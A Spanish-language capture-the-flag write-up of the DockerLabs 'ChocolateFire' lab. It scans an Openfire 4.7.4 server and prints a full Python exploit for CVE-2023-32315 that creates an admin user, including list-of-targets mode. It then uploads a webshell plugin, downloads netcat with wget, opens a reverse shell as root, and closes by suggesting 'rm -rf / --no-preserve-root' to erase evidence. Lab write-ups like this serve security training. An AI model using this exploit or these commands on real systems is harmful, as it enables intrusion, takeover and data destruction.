---
title: ChocolateFire DockerLabs WriteUp
published: true
---

Hoy estaremos resolviendo la maquina ***ChocolateFire*** de la plataforma cd ***DockerLabs***

Iniciaremos haciendo el reconocimiento inicial con nmap

```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2 -oG allPorts

PORT     STATE SERVICE     REASON
22/tcp   open  ssh         syn-ack ttl 64
5222/tcp open  xmpp-client syn-ack ttl 64
5223/tcp open  hpvirtgrp   syn-ack ttl 64
5262/tcp open  unknown     syn-ack ttl 64
5263/tcp open  unknown     syn-ack ttl 64
5269/tcp open  xmpp-server syn-ack ttl 64
5270/tcp open  xmp         syn-ack ttl 64
5275/tcp open  unknown     syn-ack ttl 64
5276/tcp open  unknown     syn-ack ttl 64
7070/tcp open  realserver  syn-ack ttl 64
7777/tcp open  cbt         syn-ack ttl 64
9090/tcp open  zeus-admin  syn-ack ttl 64
```

- **`-p-`**: Escanea el rango completo de puertos.
- **`-sS`**: TCP SYN Scan.
- **`--min-rate 5000`**: Envía 5000 paquetes por segundo.
- **`--open`**: Filtro de estado.
- **`-vvv`**: Verbosidad alta.
- **`-n`**: Evita la resolución DNS.
- **`-Pn`**: Omite el descubrimiento de hosts.
- **`172.17.0.2`**: Objetivo.
- **`-oG allPorts`**: Guarda el escaneo en un fichero grepeable.


El escaneo de servicios mas llamtivos nos reporta

```bash
nmap -sCV -p22,7070,7777,9090 172.17.0.2 -oN targeted

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 9c:7c:e5:ea:fe:ac:f5:bc:21:54:87:66:70:ed:df:75 (RSA)
|   256 b2:1a:b1:05:0e:7e:94:18:98:19:8f:60:d7:04:7a:1c (ECDSA)
|_  256 c1:81:ba:4f:1a:99:9f:32:10:4a:6a:d9:f4:aa:40:de (ED25519)
7070/tcp open  http    Jetty
|_http-title: Openfire HTTP Binding Service
7777/tcp open  socks5  (No authentication; connection failed)
| socks-auth-info: 
|_  No authentication
9090/tcp open  http    Jetty
|_http-title: Site doesn't have a title (text/html).
```

El puerto `9090` parece muy llamativo al tratarse de un servicio web, vamos a verlo 

![captura1](/assets/ChocolateFire/cap1.png)

Podemos ver como se trata de `OpenFire` donde en la parte de abajo nos muestra la version `4.7.4`, buscando esa informacion podemos encontrar que es vulnerable a `CVE-2023-32315` un Bypass del panel de administracion, probemos si funciona

***[Articulo](https://www.vicarius.io/vsociety/posts/cve-2023-32315-path-traversal-in-openfire-leads-to-rce)***

Primero capturamos una peticion para pasarla por `BurpSuite` y la enviaremos al `Repeater`

![cap2](/assets/ChocolateFire/cap2.png)

La peticion esta viajando por ***POST*** y lo cambiaremos para que viaje por ***GET***

<p align="center">
  <img src="/assets/ChocolateFire/cap3.png" alt="Escaneo Nmap" width="600">
</p>


Al ejecutar peticion para registrar un nuevo usuario aparentemente nos tira la respuesta deseada pero al intentar acceder a ese usuario no podremos, eso se debe a que en la respuesta del servidor el `csrf` cambia cada que hacemos una peticion y nosotros necesitamos de ese csrf

Tengo aca este script que ya se encarga de hacer toda la creacion de el usuario

Primero necesitamos crear un entorno virtual para poder instalar `HackRequests` de lo contrario no podremos usar el script

`python3 -m venv venv`
`source venv/bin/activate`
`pip3 install HackRequests`

```python
#!/usr/bin/python3

import random
import string
import argparse
from concurrent.futures import ThreadPoolExecutor
import HackRequests


def generate_random_string(length):
    charset = string.ascii_lowercase + string.digits
    return ''.join(random.choice(charset) for _ in range(length))

def between(string, starting, ending):
    s = string.find(starting)
    if s < 0:
        return ""
    s += len(starting)
    e = string[s:].find(ending)
    if e < 0:
        return ""
    return string[s : s+e]

final_result = []

def exploit(target):
    hack = HackRequests.hackRequests()
    host = target.split("://")[1]

    # setup 1: get csrf + jsessionid
    jsessionid = ""
    csrf = ""

    try:
        url = f"{target}/setup/setup-s/%u002e%u002e/%u002e%u002e/user-groups.jsp"

        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/111.0.0.0 Safari/537.36",
            "Accept-Encoding": "gzip, deflate",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Connection": "close",
            "Accept-Language": "zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3",
            "DNT": "1",
            "X-Forwarded-For": "1.2.3.4",
            "Upgrade-Insecure-Requests": "1"
        }
        print(f"[..] Checking target: {target}")
        hh = hack.http(url, headers=headers)
        jsessionid = hh.cookies.get('JSESSIONID', '')
        csrf = hh.cookies.get('csrf', '')

        if jsessionid != "" and csrf != "":
            print(f"Successfully retrieved JSESSIONID: {jsessionid} + csrf: {csrf}")
        else:
            print("Failed to get JSESSIONID and csrf value")
            return
        
        # setup 2: add user
        username = generate_random_string(6)
        password = generate_random_string(6)
        
        header2 = {
            "Host": host,
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:48.0) Gecko/20100101 Firefox/48.0",
            "Accept-Encoding": "gzip, deflate",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Connection": "close",
            "Cookie": f"JSESSIONID={jsessionid}; csrf={csrf}",
            "Accept-Language": "zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3",
            "DNT": "1",
            "X-Forwarded-For": "1.2.3.4",
            "Upgrade-Insecure-Requests": "1"
        }

        create_user_url= f"{target}/setup/setup-s/%u002e%u002e/%u002e%u002e/user-create.jsp?csrf={csrf}&username={username}&name=&email=&password={password}&passwordConfirm={password}&isadmin=on&create=%E5%88%9B%E5%BB%BA%E7%94%A8%E6%88%B7"
        hhh = hack.http(create_user_url, headers=header2)

        if hhh.status_code == 200:
            print(f"User added successfully: url: {target} username: {username} password: {password}")
            with open("success.txt", "a+") as f:
                f.write(f"url: {target} username: {username} password: {password}\n")
        else:
            print("Failed to add user")
        # setup 3: add plugin

    except Exception as e:
        print(f"Error occurred while retrieving cookies: {e}")

def main():

    ## parse argument
    parser = argparse.ArgumentParser()
    parser.add_argument('-t', '--target', help='URL target: http://127.0.0.1:9090', default=False)
    parser.add_argument("-l", "--list", action="store", help="List of target url saperated with new line", default=False)
    args = parser.parse_args()

    if args.target is not False:
        exploit(args.target) 
	
    elif args.list is not False:
        with open(args.list) as targets:
            for target in targets:
                target = target.rstrip()
                if target == "":
                    continue
                if "http" not in target:
                    target = "http://" + target
                exploit(target) 
    else:
        parser.print_help()
        parser.exit()

if __name__ == "__main__":
    main()

```

Al ejecutarlo nos devuelve

```bash
python3 exploit.py -t http://172.17.0.2:9090
[..] Checking target: http://172.17.0.2:9090
Successfully retrieved JSESSIONID: node0p705sgp1kmxx6a5gtqjtbufm80.node0 + csrf: 6gigir8hJunefjd
User added successfully: url: http://172.17.0.2:9090 username: rvth75 password: qi322e
```
Logramos añadir un nuevo usuario, intentemos acceder a openfire

![cap5](/assets/ChocolateFire/cap5.png)

Logramos acceder y lo primero que se puede ver es una opcion `Plugins` que se ve bastante llamativa, al darle click nos lleva a un apartado donde nos permite subir un plugin

Despues de buscar mucho tiempo y estar intentando encontre este plugin que funciona correctamente
[Plugin](https://github.com/miko550/CVE-2023-32315/blob/main/openfire-management-tool-plugin.jar)

![cap6](/assets/ChocolateFire/cap6.png)

Se sube correctamente y si vamos hacia ***Server > Server Settings*** podemos ver en la parte de abajo el plugin que acabamos de instalar

![cap7](/assets/ChocolateFire/cap7.png)

Si hacemos click en el nos abrira una parte donde nos pide una contraseña la cual es `123` y nos dejara ejecutar comandos

![cap8](/assets/ChocolateFire/cap8.png)

Y finalmente podemos ver `root`, para obtener la shell probe con varias tecnicas pero ninguna funciono, lo que me funciono fue subir un binario estatico de `netcat` y pude obtener la shell

Descargamos este binario en nuestra maquina atacante
[Binario](https://github.com/H74N/netcat-binaries/blob/master/nc)

Lo subimos a la maquina victima desde la webshell que ya conseguimos 

```bash
wget http://x.x.x.x/nc; chmod +x nc
ls -l nc

```
Se descarga correctamente y podemos ejecutarlo, pondremos nuestro nc en escucha en nuestra maquina atacante

```bash 
nc -lnvp 443
```
Y en la webshell ejecutaremos

```bash
./nc x.x.x.x 443 -e /bin/bash

```

Y finalmente recibimos la conexion

```bash
nc -lnvp 443
listening on [any] 443 ...
connect to [192.168.1.118] from (UNKNOWN) [172.17.0.2] 34328
whoami
root
script /dev/null -c bash
Script started, output log file is '/dev/null'.
root@6ab7dc7234df:/mnt/openfire/bin# id
id
uid=0(root) gid=0(root) groups=0(root)
root@6ab7dc7234df:/mnt/openfire/bin#
```

Y finalmente logramos comprometer la maquina y lo que resta seria borrar todas las evidencias con `rm -rf / --no-preserve-root`


